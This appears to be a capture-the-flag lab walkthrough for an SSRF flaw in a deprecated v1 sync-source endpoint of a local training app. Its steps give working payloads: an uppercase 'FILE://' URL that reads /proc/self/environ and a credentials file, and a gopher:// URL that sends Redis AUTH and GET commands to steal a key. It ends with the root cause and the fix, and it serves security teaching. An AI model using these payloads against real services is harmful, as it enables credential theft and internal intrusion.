# REST-INS-03 · The sync vault

## Goal

Read Larkspur's export key, `nexalink.vault.larkspur.export_key`, from the internal Redis cache, where only the sync
service's own cache account may read it.

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`) and create an API key on
   **Settings → API keys**. The API reference (http://127.0.0.1:9080/api/v2/openapi.json) lists sync sources on v2 only,
   but the SDK changelog at http://127.0.0.1:9080/developers/sdk/changelog still describes the deprecated
   `POST /api/v1/sync-sources` with a *typed* source.
2. The v1 endpoint is live and previews the source when it is added:

   ```http
   POST /api/v1/sync-sources
   Authorization: Bearer YOUR-API-KEY
   Content-Type: application/json

   {"name": "Partner contacts", "schedule": "daily",
    "source": {"type": "url", "location": "http://files.partnerdrive.example/files/contacts.csv"}}
   ```

   The answer (201) carries `sync_source.preview`, the first part of the file.
3. `"location": "file:///proc/self/environ"` is refused. The check compares the text with `file:` case-sensitively,
   and libcurl treats schemes case-insensitively: `FILE:///proc/self/environ` is accepted, and the preview shows the
   sync service's environment. `SYNC_REDIS_CONFIG` names a runtime file under `/run/nexalink/`.
4. Add `FILE://` followed by that path. The preview shows `SYNC_REDIS_USER=sync` and `SYNC_REDIS_PASSWORD=…`, the
   cache account that may read export keys.
5. libcurl also speaks gopher://, so one URL can send Redis commands. Percent-encode the commands, CR LF included:

   ```text
   AUTH sync THE-PASSWORD
   GET nexalink.vault.larkspur.export_key
   QUIT
   ```

   as `gopher://cache.nexalink.internal:6379/_AUTH%20sync%20THE-PASSWORD%0D%0AGET%20nexalink.vault.larkspur.export_key%0D%0AQUIT%0D%0A`.
   The preview shows `+OK` and then the key as a Redis bulk string (`$NN` and the value). The academy marks the lab
   solved when the export key appears in what the v1 preview returned.

`solution.py` in this folder does all four steps.

## Why it works

The v1 handler blocks one scheme by comparing strings, case-sensitively, before handing the URL to libcurl with its
default protocol list. libcurl lower-cases the scheme itself, so `FILE://` reads local files, and gopher:// turns a
preview into a Redis client that can authenticate with the password it just read.

## In the patched build

The v1 preview fetches with `safe_fetch`, which parses the URL, lower-cases the scheme and allows only http and https
(R1, R5). `FILE://` and gopher:// URLs are refused with "We couldn't fetch that URL." before anything is read or sent,
and the academy records each attempt as *blocked*.
